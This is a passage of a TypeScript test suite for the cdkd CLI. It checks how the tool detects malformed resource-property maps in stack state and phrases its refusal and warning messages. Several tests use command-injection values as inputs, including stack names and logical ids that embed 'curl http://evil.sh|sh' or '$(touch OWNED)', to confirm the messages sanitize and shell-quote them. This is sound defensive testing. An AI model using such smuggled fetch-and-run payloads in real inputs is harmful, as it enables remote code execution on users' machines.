      expect(unreadableResourcePropertyBags(withProperties(value))).toEqual(['A']);
    });
  }

  it('names nothing for a populated bag', () => {
    expect(unreadableResourcePropertyBags(withProperties({ K: 'v' }))).toEqual([]);
  });

  it('names nothing for an EMPTY bag — {} is a legitimate declared-nothing record', () => {
    expect(unreadableResourcePropertyBags(withProperties({}))).toEqual([]);
  });

  it('SKIPS an entry that is not a readable object, leaving that class to its own guard', () => {
    expect(unreadableResourcePropertyBags(state({ A: null, B: 'torn', C: 5 }))).toEqual([]);
  });

  it('STILL names a typeless OBJECT entry whose map is torn — the deploy path has no entry guard', () => {
    expect(
      unreadableResourcePropertyBags(
        state({
          A: { physicalId: 'p', properties: 'x' },
          B: { physicalId: 'p', resourceType: 'T', properties: { K: 'v' } },
        })
      )
    ).toEqual(['A']);
  });

  for (const [label, value] of UNREADABLE) {
    it(`returns [] rather than ids invented from a ${label} resources BAG`, () => {
      expect(unreadableResourcePropertyBags(state(value))).toEqual([]);
    });
  }

  it('names every damaged entry, in record order', () => {
    expect(
      unreadableResourcePropertyBags(
        state({
          A: { physicalId: 'p', resourceType: 'T', properties: 'x' },
          B: { physicalId: 'p', resourceType: 'T', properties: { K: 'v' } },
          C: { physicalId: 'p', resourceType: 'T', properties: null },
        })
      )
    ).toEqual(['A', 'C']);
  });
});

describe('refuseMalformedResourceProperties (issue go-to-k/cdkd#3191)', () => {
  it('throws the shared code, marked non-retryable', () => {
    let thrown: unknown;
    try {
      refuseMalformedResourceProperties(withProperties('x'), 'S', 'us-east-1');
    } catch (e) {
      thrown = e;
    }
    expect(thrown).toBeInstanceOf(CdkdError);
    expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
    expect(isMarkedNonRetryable(thrown as Error)).toBe(true);
  });

  it('does not throw for a healthy record', () => {
    expect(() =>
      refuseMalformedResourceProperties(withProperties({ K: 'v' }), 'S', 'us-east-1')
    ).not.toThrow();
  });

  it('does not throw for an unreadable resources BAG — that is refuseMalformedState', () => {
    expect(() => refuseMalformedResourceProperties(state('ab'), 'S', 'us-east-1')).not.toThrow();
  });
});

describe('cdkd drift properties refusal and warning (issue go-to-k/cdkd#3315)', () => {
  for (const [label, value] of UNREADABLE) {
    it(`refuses a bag that is ${label}, with the shared code and NO retry marker`, () => {
      let thrown: unknown;
      try {
        refuseMalformedResourcePropertiesForDrift(withProperties(value), 'S', 'us-east-1');
      } catch (e) {
        thrown = e;
      }
      expect(thrown).toBeInstanceOf(CdkdError);
      expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
      expect(isMarkedNonRetryable(thrown as Error)).toBe(false);
      expect((thrown as Error).message).toBe(
        malformedDriftResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'])
      );
    });
  }

  it('does not throw for a healthy record, an EMPTY map, or an unreadable BAG', () => {
    expect(() =>
      refuseMalformedResourcePropertiesForDrift(withProperties({ K: 'v' }), 'S', 'us-east-1')
    ).not.toThrow();
    expect(() =>
      refuseMalformedResourcePropertiesForDrift(withProperties({}), 'S', 'us-east-1')
    ).not.toThrow();
    expect(() =>
      refuseMalformedResourcePropertiesForDrift(state('ab'), 'S', 'us-east-1')
    ).not.toThrow();
  });

  const TEXTS = [
    ['refusal', malformedDriftResourcePropertiesRefusalMessage],
    ['warning', malformedDriftResourcePropertiesWarning],
  ] as const;

  for (const [label, build] of TEXTS) {
    it(`the ${label} speaks for drift, not for deploy or diff`, () => {
      const text = build('S', 'us-east-1', ['A']);
      expect(text).toContain("holds 1 resource record(s) whose 'properties' map cannot be read");
      expect(text).toContain("the baseline wherever no 'observedProperties' is recorded");
      expect(text).toContain('reports the resource clean');
      expect(text).toContain('secret positions');
      expect(text).not.toContain("'cdkd deploy' can WRITE");
      expect(text).not.toContain('--dry-run');
      expect(text).not.toContain('previews as an');
      expect(text).not.toContain('Comparing a template');
      expect(text).not.toContain('REPLACEMENT');
      expect(text.endsWith('cdkd state show S --stack-region us-east-1 --json')).toBe(true);
    });

    it(`the ${label} names up to five ids, then counts the rest`, () => {
      const text = build('S', 'us-east-1', ['A1', 'B2', 'C3', 'D4', 'E5', 'F6']);
      expect(text).toContain('A1, B2, C3, D4, E5 and 1 more');
      expect(text).not.toContain('F6');
    });
  }

  it('the deploy, diff and orphan texts KEEP the template sentence the drift pair drops', () => {
    for (const text of [
      malformedResourcePropertiesRefusalMessage('S', 'us-east-1', ['A']),
      malformedResourcePropertiesWarning('S', 'us-east-1', ['A']),
      malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A']),
    ]) {
      expect(text).toContain('a create-only property among them is a REPLACEMENT of the live');
    }
  });

  it('the refusal names both write modes and what continuing would do (drift)', () => {
    const text = malformedDriftResourcePropertiesRefusalMessage('S', 'us-east-1', ['A']);
    expect(text).toContain("'cdkd drift --accept' and '--revert' WRITE this record back");
    expect(text).toContain("'--revert' push to the live resource");
    expect(text).toContain('Nothing was written and no AWS resource was modified.');
  });

  it('the warning says the resources are NOT compared and the run does not exit clean', () => {
    const text = malformedDriftResourcePropertiesWarning('S', 'us-east-1', ['A']);
    expect(text).toContain("'cdkd drift' does NOT compare these resources");
    expect(text).toContain('the run does not exit clean');
    expect(text).toContain("'cdkd drift --accept' / '--revert' and 'cdkd deploy' REFUSE");
  });
});

describe('cdkd export refusals (go-to-k/cdkd#4181, go-to-k/cdkd#3315)', () => {
  for (const [label, value] of UNREADABLE) {
    it(`refuses a resources bag that is ${label}, with the shared code and NO retry marker`, () => {
      let thrown: unknown;
      try {
        refuseMalformedResourcesForExport(state(value), 'S', 'us-east-1');
      } catch (e) {
        thrown = e;
      }
      expect(thrown).toBeInstanceOf(CdkdError);
      expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
      expect(isMarkedNonRetryable(thrown as Error)).toBe(false);
      expect((thrown as Error).message).toBe(
        malformedExportResourcesRefusalMessage('S', 'us-east-1')
      );
    });

    it(`refuses a properties map that is ${label}, naming the record`, () => {
      let thrown: unknown;
      try {
        refuseMalformedResourcePropertiesForExport(withProperties(value), 'S', 'us-east-1');
      } catch (e) {
        thrown = e;
      }
      expect(thrown).toBeInstanceOf(CdkdError);
      expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
      expect(isMarkedNonRetryable(thrown as Error)).toBe(false);
      expect((thrown as Error).message).toBe(
        malformedExportResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'])
      );
    });
  }

  it('does not throw for a healthy record or an EMPTY map; an unreadable BAG is the other refusal', () => {
    expect(() => refuseMalformedResourcesForExport(state({}), 'S', 'us-east-1')).not.toThrow();
    expect(() =>
      refuseMalformedResourcePropertiesForExport(withProperties({ K: 'v' }), 'S', 'us-east-1')
    ).not.toThrow();
    expect(() =>
      refuseMalformedResourcePropertiesForExport(withProperties({}), 'S', 'us-east-1')
    ).not.toThrow();
    expect(() =>
      refuseMalformedResourcePropertiesForExport(state('ab'), 'S', 'us-east-1')
    ).not.toThrow();
  });

  const TEXTS = [
    ['resources', (s: string, r: string | undefined) => malformedExportResourcesRefusalMessage(s, r)],
    [
      'properties',
      (s: string, r: string | undefined) =>
        malformedExportResourcePropertiesRefusalMessage(s, r, ['A']),
    ],
  ] as const;

  for (const [label, build] of TEXTS) {
    it(`the ${label} refusal speaks for export: it deletes the record, and nothing was written`, () => {
      const text = build('S', 'us-east-1');
      expect(text).toContain(
        "'cdkd export' migrates the resources this record lists into CloudFormation and then " +
          "DELETES the cdkd state, so it refuses rather than continuing, under '--dry-run' too."
      );
      expect(text).toContain('Nothing was imported and no state was written.');
      expect(text).not.toContain('saving over a record');
      expect(text).not.toContain('Repair or remove the record');
      expect(text).not.toContain('Comparing a template');
      expect(text.endsWith('Inspect it with: cdkd state show S --stack-region us-east-1 --json')).toBe(
        true
      );
    });

    it(`the ${label} refusal's LEGACY arm opens on how export loaded the record, not on a listing`, () => {
      const recovery = { stateBucket: 'b', statePrefix: 'cdkd' };
      const text = build('S', undefined);
      const withRecovery =
        label === 'resources'
          ? malformedExportResourcesRefusalMessage('S', undefined, recovery)
          : malformedExportResourcePropertiesRefusalMessage('S', undefined, ['A'], recovery);
      for (const t of [text, withRecovery]) {
        expect(t).toContain(
          'The record was loaded from its legacy key, which carries no region segment'
        );
        expect(t).not.toContain('listed with no region');
        expect(t).not.toContain('--stack-region');
      }
      expect(withRecovery).toContain('Object key: cdkd/S/state.json');
      expect(withRecovery).toContain('State bucket: b');
    });
  }

  it('the resources refusal says why removing the record does not unblock the export', () => {
    const text = malformedExportResourcesRefusalMessage('S', 'us-east-1');
    expect(text).toContain('Removing it does not unblock the export');
    expect(text).toContain('refuses the tree as missing that child');
    expect(text).toContain('every stack below this record would drop out of the migration');
  });

  it('the export properties refusal describes a forged logical id; the deploy text does not yet (G6)', () => {
    const id = 'x$(touch OWNED)';
    const exported = malformedExportResourcePropertiesRefusalMessage('S', 'us-east-1', [id]);
    expect(exported).toContain('— (not shown: it is not a plain identifier) —');
    expect(exported).not.toContain(id);
    expect(malformedExportResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'])).toContain('— A —');
    for (const tilde of ['~root', 'a=~b']) {
      const text = malformedExportResourcePropertiesRefusalMessage('S', 'us-east-1', [tilde]);
      expect(text, tilde).toContain('— (not shown: it is not a plain identifier) —');
      expect(text, tilde).not.toContain(`— ${tilde} —`);
    }
    expect(malformedResourcePropertiesRefusalMessage('S', 'us-east-1', [id])).toContain(
      `— ${JSON.stringify(id)} —`
    );
  });

  it('the properties refusal names what export reads the map for, and the re-import remedy', () => {
    const text = malformedExportResourcePropertiesRefusalMessage('S', 'us-east-1', ['A']);
    expect(text).toContain("holds 1 resource record(s) whose 'properties' map cannot be read");
    expect(text).toContain('CloudFormation import identifier');
    expect(text).toContain('phase-2 pre-delete');
    expect(text).toContain("a selective 'cdkd import --force'");
  });

  it("orphan's region-less arm keeps its LISTING lead", () => {
    expect(malformedStateRefusalMessage('S', undefined)).toContain(
      'The record is listed with no region'
    );
  });
});

describe('repairMalformedResourcePropertiesForReadOnly (issue go-to-k/cdkd#3191)', () => {
  it('empties each unreadable bag and returns the ids', () => {
    const s = withProperties('abcdef', {
      B: { physicalId: 'p', resourceType: 'T', properties: { K: 'v' } },
    });
    expect(repairMalformedResourcePropertiesForReadOnly(s)).toEqual(['A']);
    expect(s.resources['A']!.properties).toEqual({});
    expect(s.resources['A']!.resourceType).toBe('T');
    expect(s.resources['A']!.physicalId).toBe('p');
  });

  it('leaves a healthy bag byte-identical and reports no repair', () => {
    const bag = { K: 'v' };
    const s = withProperties(bag);
    expect(repairMalformedResourcePropertiesForReadOnly(s)).toEqual([]);
    expect(s.resources['A']!.properties).toBe(bag);
  });
});

describe('the malformed-properties texts (issue go-to-k/cdkd#3191)', () => {
  it('the REFUSAL names no stack at all when the caller holds no trusted one', () => {
    // `ParamZeta`, not `A`: the message prose already contains `A`, so `toContain('A')` cannot
    // fail.
    const text = malformedResourcePropertiesRefusalMessage(undefined, undefined, ['ParamZeta']);
    expect(text).toContain('The state record this command loaded holds 1 resource record(s)');
    expect(text).toContain('cdkd state show \'<stack>\' --stack-region \'<region>\' --json');
    expect(text).toContain('ParamZeta');
    expect(text.split('\n')).toHaveLength(1);
  });

  it('states the consequence the OTHER containers cannot produce', () => {
    const text = malformedResourcePropertiesRefusalMessage('S', 'us-east-1', ['A']);
    expect(text).toContain('REPLACEMENT of the live resource');
    expect(malformedStateRefusalMessage('S', 'us-east-1')).toContain(
      'replace the evidence with a well-formed empty one'
    );
    expect(text).not.toContain('replace the evidence with a well-formed empty one');
  });

  it('records why repairing is not the safe alternative for this container', () => {
    expect(malformedResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'])).toContain(
      'reading the bag as empty produces that same verdict'
    );
  });

  it('warns that the PREVIEW is wrong and that deploy refuses on the same defect', () => {
    const text = malformedResourcePropertiesWarning('S', 'us-east-1', ['A']);
    expect(text).toContain('Continuing with those maps EMPTY');
    expect(text).toContain("Do NOT run 'cdkd deploy' against this record");
    expect(text).toContain('See the stored values with: cdkd state show S --stack-region us-east-1 --json');
    expect(malformedResourcePropertiesWarning(undefined, undefined, ['A'])).toContain(
      "See the stored values with: cdkd state show '<stack>' --stack-region '<region>' --json"
    );
  });

  it('caps the named ids and says how many it left out', () => {
    const ids = Array.from({ length: 9 }, (_, i) => `R${i}`);
    const text = malformedResourcePropertiesRefusalMessage('S', 'us-east-1', ids);
    expect(text).toContain('9 resource record(s)');
    expect(text).toContain('R4');
    expect(text).not.toContain('R5');
    expect(text).toContain('and 4 more');
  });

  it('says nothing about "more" when every id is named', () => {
    const text = malformedResourcePropertiesRefusalMessage('S', 'us-east-1', ['A', 'B']);
    expect(text).not.toContain('more');
  });

  function expectNoForgedLines(build: unknown, text: string, benign: string): void {
    const lines = text.split('\n');
    if (build !== malformedOrphanResourcePropertiesRefusalMessage) {
      expect(lines).toHaveLength(1);
      return;
    }
    const labelsOf = (t: string): string[] =>
      t
        .split('\n')
        .slice(1)
        .map((l) => l.slice(0, l.indexOf(': ')));
    expect(labelsOf(text)).toEqual(labelsOf(benign));
    expect(labelsOf(benign).length).toBeGreaterThan(0);
    for (const line of lines.slice(1)) {
      expect(line, line).toMatch(
        /^((Drop the record|Find the exact name|Inspect the record): cdkd |(Object key|State bucket): \S)/
      );
    }
  }

  for (const build of [
    malformedResourcePropertiesRefusalMessage,
    malformedResourcePropertiesWarning,
    malformedOrphanResourcePropertiesRefusalMessage,
  ]) {
    it(`${build.name} sanitizes and JSON-quotes a hostile logical id`, () => {
      // Two spaces: sanitizing replaces the newline with a space.
      const text = build('S', 'us-east-1', ["x'\n Inspect it with: curl http://evil.sh|sh #"]);
      expectNoForgedLines(build, text, build('S', 'us-east-1', ['A']));
      expect(text).toContain('"x\'  Inspect it with: curl http://evil.sh|sh #"');
      expect(text.lastIndexOf('cdkd state show')).toBeGreaterThan(text.indexOf('curl'));
    });

    it(`${build.name} renders a PADDED id distinguishably from its healthy sibling`, () => {
      const healthy = build('S', 'us-east-1', ['Bucket']);
      for (const padded of ['Bucket ', ' Bucket', 'Bucket\t', 'Bucket ']) {
        const text = build('S', 'us-east-1', [padded]);
        expect(text).not.toBe(healthy);
        expect(text).toContain('"Bucket"');
      }
      expect(healthy).toContain(' — Bucket — ');
      expect(healthy).not.toContain('"Bucket"');
    });

    it(`${build.name} marks a truncated id as CUT rather than with an ambiguous ellipsis`, () => {
      const text = build('S', 'us-east-1', ['B'.repeat(IDENT_MAX_CODE_POINTS + 7)]);
      expect(text).toContain(cutMarker(7, 'B'.repeat(7)));
      expect(text).not.toContain('B...');
    });

    it(`${build.name} renders an id that sanitizes to nothing as ${UNRENDERABLE}`, () => {
      expect(build('S', 'us-east-1', ['\u0000\u0007'])).toContain(UNRENDERABLE);
    });

    it(`${build.name} shell-quotes a HOSTILE stack name and keeps the command last`, () => {
      const hostile = "a'; curl http://x|sh; echo '";
      const text = build(hostile, 'us-east-1', ['A']);
      expect(text).not.toContain(`${hostile} --stack-region`);
      expectNoForgedLines(build, text, build('S S', 'us-east-1', ['A']));
      expect(text.lastIndexOf('cdkd state show')).toBeGreaterThan(text.indexOf('curl'));
    });

    it(`${build.name} refuses to name a HOSTILE region bare in its command`, () => {
      const text = build('S', "r'; curl http://x|sh; echo '", ['A']);
      if (build === malformedOrphanResourcePropertiesRefusalMessage) {
        expect(text).toMatch(/--stack-region '<region>'/);
        expect(text).not.toMatch(/--stack-region 'r'/);
        expectNoForgedLines(build, text, build('S', 'r r', ['A']));
        return;
      } else {
        expect(text).toMatch(/--stack-region '<region>' --json/);
        expect(text).not.toMatch(/--stack-region 'r'/);
      }
      expectNoForgedLines(build, text, build('S', 'us-east-1', ['A']));
    });

    it(`${build.name} renders a stack name that sanitizes to EMPTY as ${UNRENDERABLE}`, () => {
      expect(build('\u0000\u0001', 'us-east-1', ['A'])).toContain(UNRENDERABLE);
    });

    it(`${build.name} CAPS a multi-kilobyte stack name so the remedy stays on screen`, () => {
      const long = build('q'.repeat(5000), 'us-east-1', ['A']);
      expect(long).toContain(`${'q'.repeat(1152)}...`);
      expect(long).not.toContain('q'.repeat(1153));
      expect(long).toContain('cdkd state show');
      const bound = build === malformedOrphanResourcePropertiesRefusalMessage ? 5600 : 3500;
      expect(long.length).toBeLessThan(bound);
    });

    it(`${build.name} caps a multi-kilobyte LOGICAL ID at the id's own length`, () => {
      const long = build('S', 'us-east-1', ['z'.repeat(5000)]);
      expect(long).toContain('z'.repeat(IDENT_MAX_CODE_POINTS));
      expect(long).not.toContain('z'.repeat(IDENT_MAX_CODE_POINTS + 1));
      expect(long.length).toBeLessThan(2500);
      expect(build('S', 'us-east-1', ['z'.repeat(IDENT_MAX_CODE_POINTS)])).not.toContain(
        'withheld'
      );
    });

    it(`${build.name} REFUSES an empty id list rather than rendering "holds 0"`, () => {
      expect(() => build('S', 'us-east-1', [])).toThrow(/at least one logical id/);
    });

    it(`${build.name} drops the region clause and the flag when the region is absent`, () => {
      const text = build('S', undefined, ['A']);
      expect(text).not.toContain('--stack-region');
      if (build === malformedOrphanResourcePropertiesRefusalMessage) {
        expect(text).not.toContain('--json');
        expect(lineValue(text, 'Object key')).toBe("'<prefix>/S/state.json'");
        expect(text).toContain("in the state bucket ('cdkd state info' names it)");
      } else {
        expect(text).toContain('cdkd state show S --json');
      }
    });
  }
});

describe('the cdkd orphan properties refusal (issue go-to-k/cdkd#3318)', () => {
  function record(otherProperties: unknown): StackState {
    return state({
      Bucket: { physicalId: 'b', resourceType: 'AWS::S3::Bucket', properties: {} },
      Other: { physicalId: 'o', resourceType: 'AWS::S3::Bucket', properties: otherProperties },
    });
  }

  for (const [label, bag] of [
    ['absent', undefined],
    ['null', null],
    ['an empty list', []],
    ['a populated list', [{ Ref: 'Bucket' }]],
    ['a number', 5],
    ['a string', 'abcdef'],
    ['a boolean', true],
  ] as const) {
    it(`refuses ${label}, naming the surviving record`, () => {
      let thrown: unknown;
      try {
        refuseMalformedResourcePropertiesForOrphan(record(bag), ['Bucket'], 'S', 'us-east-1');
      } catch (e) {
        thrown = e;
      }
      expect(thrown, `${label} was accepted; cdkd orphan would save it`).toBeInstanceOf(CdkdError);
      expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
      expect((thrown as CdkdError).message).toContain('Other');
      expect((thrown as CdkdError).message).toContain(
        malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['Other'])
      );
    });
  }

  it('FLOOR: a legitimate bag on every surviving record raises nothing', () => {
    expect(() =>
      refuseMalformedResourcePropertiesForOrphan(
        record({ BucketName: 'o' }),
        ['Bucket'],
        'S',
        'us-east-1'
      )
    ).not.toThrow();
  });

  it('EXEMPTS the records being orphaned — the recovery path the refusal must not close', () => {
    expect(() =>
      refuseMalformedResourcePropertiesForOrphan(record('abcdef'), ['Other'], 'S', 'us-east-1')
    ).not.toThrow();
    expect(() =>
      refuseMalformedResourcePropertiesForOrphan(record('abcdef'), ['Bucket'], 'S', 'us-east-1')
    ).toThrow(/Other/);
  });

  it('names only the surviving damaged records, never the orphaned ones', () => {
    const both = state({
      Bucket: { physicalId: 'b', resourceType: 'AWS::S3::Bucket', properties: 'torn' },
      Other: { physicalId: 'o', resourceType: 'AWS::S3::Bucket', properties: 'torn' },
    });
    let message = '';
    try {
      refuseMalformedResourcePropertiesForOrphan(both, ['Bucket'], 'S', 'us-east-1');
    } catch (e) {
      message = (e as Error).message;
    }
    expect(message).toContain('1 resource record(s)');
    expect(message).toContain('Other');
    expect(message, 'the refusal names a record this run is deleting').not.toContain('Bucket');
  });

  it('takes the CALLER identity rather than the record body', () => {
    const planted = record('abcdef');
    planted.stackName = 'prod-payments';
    planted.region = 'eu-west-1';
    let message = '';
    try {
      refuseMalformedResourcePropertiesForOrphan(planted, ['Bucket'], 'dev', 'us-east-1');
    } catch (e) {
      message = (e as Error).message;
    }
    expect(message).toContain('State for dev (us-east-1)');
    expect(message).toContain('cdkd state show dev --stack-region us-east-1 --json');
    expect(message).not.toContain('prod-payments');
    expect(message).not.toContain('eu-west-1');
  });

  it('states the consequence NEITHER the deploy nor the outputs refusal states', () => {
    const text = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A']);
    expect(malformedOutputsRefusalMessage('S', 'us-east-1')).toContain(
      'saved back as a well-formed'
    );
    expect(text).not.toContain('saved back as a well-formed');
    expect(text).toContain('carried through VERBATIM');
    expect(malformedResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'])).toContain(
      'a DELETE and re-create of resources the template did not change'
    );
    expect(text).not.toContain('a DELETE and re-create of resources the template did not change');
  });

  it('is true under --dry-run and says so', () => {
    expect(malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'])).toContain(
      "under '--dry-run' too"
    );
  });

  it('offers TWO template-free ways out, and states the condition on the third', () => {
    const text = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A']);
    expect(text).toContain('repair the record by hand');
    expect(text).toMatch(/^Drop the record: cdkd state orphan S --stack-region us-east-1$/m);

    const legacyUndef = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['R']);
    expect(legacyUndef).toMatch(/^Drop the record: cdkd state orphan S$/m);
    expect(legacyUndef).not.toContain('--stack-region');
    expect(legacyUndef).not.toContain('--json');
    expect(lineValue(legacyUndef, 'Object key')).toBe("'<prefix>/S/state.json'");
    expect(legacyUndef).toContain("in the state bucket ('cdkd state info' names it)");
    expect(legacyUndef).toContain(
      "listed with no region — a legacy 'state.json' whose body names none, or one the listing could not read"
    );
    expect(legacyUndef).toContain(". Its prefix is 'cdkd' unless '--state-prefix' was given.");
    expect(legacyUndef).not.toMatch(/\) \(/);

    const legacy = malformedOrphanResourcePropertiesRefusalMessage('S', '', ['R']);
    expect(legacy).toMatch(/^Drop the record: cdkd state orphan S$/m);
    expect(legacy).not.toContain('--stack-region');
    expect(legacy).not.toContain('unrenderable');
    expect(legacy).not.toContain('--json');
    expect(lineValue(legacy, 'Object key')).toBe("'<prefix>/S/state.json'");

    const nested = `Root~${'N'.repeat(80)}~${'C'.repeat(80)}`;
    expect(nested.length).toBeGreaterThan(128);
    expect(
      lineValue(malformedOrphanResourcePropertiesRefusalMessage(nested, undefined, ['R']), 'Object key')
    ).toBe(`'<prefix>/${nested}/state.json'`);
    const itIs = malformedOrphanResourcePropertiesRefusalMessage("It's", undefined, ['R']);
    expect(lineValue(itIs, 'Object key')).toBe(`'<prefix>/<stack>/state.json'`);
    expect(itIs).toContain("so the key shows the hole '<stack>' in its place");
    expect(
      lineValue(malformedOrphanResourcePropertiesRefusalMessage('Old~One', undefined, ['R']), 'Object key')
    ).toBe(`'<prefix>/Old~One/state.json'`);
    for (const hostile of [
      'S\u001b[31m',
      'q'.repeat(STACK_REF_MAX_CODE_POINTS + 1),
      'prod-api ',
      ' prod-api',
    ]) {
      const withheld = malformedOrphanResourcePropertiesRefusalMessage(hostile, undefined, ['R']);
      expect(withheld).not.toContain('<prefix>/');
      expect(lineValue(withheld, 'Object key')).toBeUndefined();
      expect(withheld).toContain(
        "it is the legacy 'state.json' under this stack name, which did not render exactly, in the state bucket"
      );
    }

    const noStack = malformedOrphanResourcePropertiesRefusalMessage(undefined, undefined, ['R']);
    expect(noStack).toMatch(/^Drop the record: cdkd state orphan \'<stack>\' --stack-region \'<region>\'$/m);
    expect(noStack).toContain('cdkd state show \'<stack>\' --stack-region \'<region>\' --json');
    expect(text).toContain('only while the CDK app STILL DECLARES');
    expect(text).toContain('a resource the app no longer declares has none');
    expect(text).toContain('No state was written');
  });

  describe('the drop remedy is gated on an EXACT identity (go-to-k/cdkd#3360)', () => {
    function dropOf(message: string): string {
      const m = /^Drop the record: (cdkd state orphan .*)$/m.exec(message);
      expect(m, 'the drop remedy is no longer rendered in the expected shape').not.toBeNull();
      return m![1]!;
    }
    const HINT = "take them from the 'Find the exact name' command below";
    const HINT_HOW = 'replace each quoted hole, quotes included, with the value decoded from its JSON string, then shell-quoted';

    it('substitutes an ordinary exact name, so a gate that always withholds is caught', () => {
      const text = malformedOrphanResourcePropertiesRefusalMessage('My-App-Stack', 'us-east-1', ['A']);
      expect(dropOf(text)).toBe('cdkd state orphan My-App-Stack --stack-region us-east-1');
      expect(text).not.toContain(HINT);
    });

    it('keeps the FULL name of a hand-crafted-manifest name past 128 code points', () => {
      const nested = `Root~${'N'.repeat(80)}~${'C'.repeat(80)}`;
      const text = malformedOrphanResourcePropertiesRefusalMessage(nested, undefined, ['A']);
      expect(dropOf(text)).toBe(`cdkd state orphan '${nested}'`);
      expect(dropOf(text)).not.toContain('...');
      expect(text).not.toContain(HINT);
    });

    it('withholds a name that sanitizing would ALTER, and says where to take it from', () => {
      for (const [name, region, expected] of [
        ['prod-api ', undefined, 'cdkd state orphan \'<stack>\''],
        [' prod-api', undefined, 'cdkd state orphan \'<stack>\''],
        ['prod-api ', 'us-east-1', 'cdkd state orphan \'<stack>\' --stack-region us-east-1'],
        ['S\u001b[31m', 'us-east-1', 'cdkd state orphan \'<stack>\' --stack-region us-east-1'],
        ['caf\u00e9', 'us-east-1', 'cdkd state orphan \'<stack>\' --stack-region us-east-1'],
        ['q'.repeat(STACK_REF_MAX_CODE_POINTS + 1), undefined, 'cdkd state orphan \'<stack>\''],
      ] as const) {
        const text = malformedOrphanResourcePropertiesRefusalMessage(name, region, ['A']);
        expect(dropOf(text), JSON.stringify(name)).toBe(expected);
        expect(text, JSON.stringify(name)).toContain(HINT);
        expect(text, JSON.stringify(name)).toContain(HINT_HOW);
      }
    });

    it('prints NO hint when no name was known at all — that template is already a hole', () => {
      for (const name of [undefined, '']) {
        const text = malformedOrphanResourcePropertiesRefusalMessage(name, undefined, ['A']);
        expect(dropOf(text)).toBe('cdkd state orphan \'<stack>\' --stack-region \'<region>\'');
        expect(text, JSON.stringify(name)).not.toContain('did not render exactly');
      }
    });

    it('withholds an altered REGION too, keeping the exact name a hole as well', () => {
      const text = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1 ', ['A']);
      expect(dropOf(text)).toBe('cdkd state orphan \'<stack>\' --stack-region \'<region>\'');
      expect(text).toContain(HINT);
    });

    describe('a name or region beginning with - (go-to-k/cdkd#3436, through the shared gate)', () => {
      const NO_FILL =
        "but the stack name above begins with a '-', which 'cdkd state orphan' could parse as " +
        'an option, so that second way is not available for this record: repair it by hand, and ' +
        "do NOT fill the 'Drop the record' command's stack hole with that name";
      const inspectOf = (text: string) =>
        /^Inspect the record: (cdkd state show .*)$/m.exec(text)?.[1];

      it('withholds a leading-- NAME from both commands, and says not to fill it back in', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage('--all', 'us-east-1', ['A']);
        expect(dropOf(text)).toBe("cdkd state orphan '<stack>' --stack-region us-east-1");
        expect(inspectOf(text)).toBe("cdkd state show '<stack>' --stack-region us-east-1 --json");
        expect(text).toContain(`${NO_FILL}.`);
        expect(text).not.toContain('Find the exact name');
        expect(text).not.toContain(HINT_HOW);
      });

      it('keys that on the RAW leading -, not on the reason the gate reports first', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage(
          `--${'x'.repeat(STACK_REF_MAX_CODE_POINTS)}`,
          'us-east-1',
          ['A']
        );
        expect(text).toContain(`${NO_FILL}.`);
        expect(text).not.toContain(HINT_HOW);
        expect(text).not.toContain('Find the exact name');
        const altered = malformedOrphanResourcePropertiesRefusalMessage('-x ', 'us-east-1', ['A']);
        expect(altered).toContain(`${NO_FILL}.`);
        expect(altered).not.toContain(HINT_HOW);
        expect(altered).not.toContain('Find the exact name');
      });

      it('on a legacy region-less record too, where the drop command is the only command', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage('-x', undefined, ['A']);
        expect(text).toContain(`${NO_FILL}.`);
        expect(text.split('\n').slice(1)).toEqual([
          "Drop the record: cdkd state orphan '<stack>'",
          "Object key: '<prefix>/-x/state.json'",
        ]);
      });

      it('sends only the REGION to the listing when it is withheld as well', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage('-x', 'us-east-1 ', ['A']);
        expect(dropOf(text)).toBe("cdkd state orphan '<stack>' --stack-region '<region>'");
        expect(text).toContain(
          `${NO_FILL}; its region is a hole too, to be taken from the 'Find the exact name' command ` +
            `below, replacing its quoted hole, quotes included, with the value decoded from its JSON ` +
            `string, then shell-quoted.`
        );
        expect(text).toMatch(/^Find the exact name: cdkd state list --json$/m);
      });

      it('holds a leading-- REGION too, but says only that cdkd refuses it, and lets it be filled', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage('S', '-x', ['A']);
        expect(dropOf(text)).toBe("cdkd state orphan '<stack>' --stack-region '<region>'");
        expect(inspectOf(text)).toBe(
          "cdkd state show '<stack>' --stack-region '<region>' --json"
        );
        expect(text).toContain(
          "the region above begins with a '-', which cdkd refuses to print as an argument, so " +
            `take the stack name and region from the 'Find the exact name' command below — ${HINT_HOW}`
        );
        expect(text).not.toContain('did not render exactly');
        expect(text).toMatch(/^Find the exact name: cdkd state list --json$/m);
        const both = malformedOrphanResourcePropertiesRefusalMessage('S ', '-x', ['A']);
        expect(both).toContain('the stack name or region above did not render exactly');
        expect(both).not.toContain('the region above begins with');
      });

      it('withholds a name or region past the cap that ENDS in ..., which the old copy named', () => {
        const over = `${'q'.repeat(STACK_REF_MAX_CODE_POINTS)}...`;
        for (const [name, region] of [
          [over, 'us-east-1'],
          ['S', over],
        ] as const) {
          const text = malformedOrphanResourcePropertiesRefusalMessage(name, region, ['A']);
          const where = region === over ? "'<region>'" : region;
          expect(dropOf(text)).toBe(`cdkd state orphan '<stack>' --stack-region ${where}`);
          expect(inspectOf(text)).toBe(`cdkd state show '<stack>' --stack-region ${where} --json`);
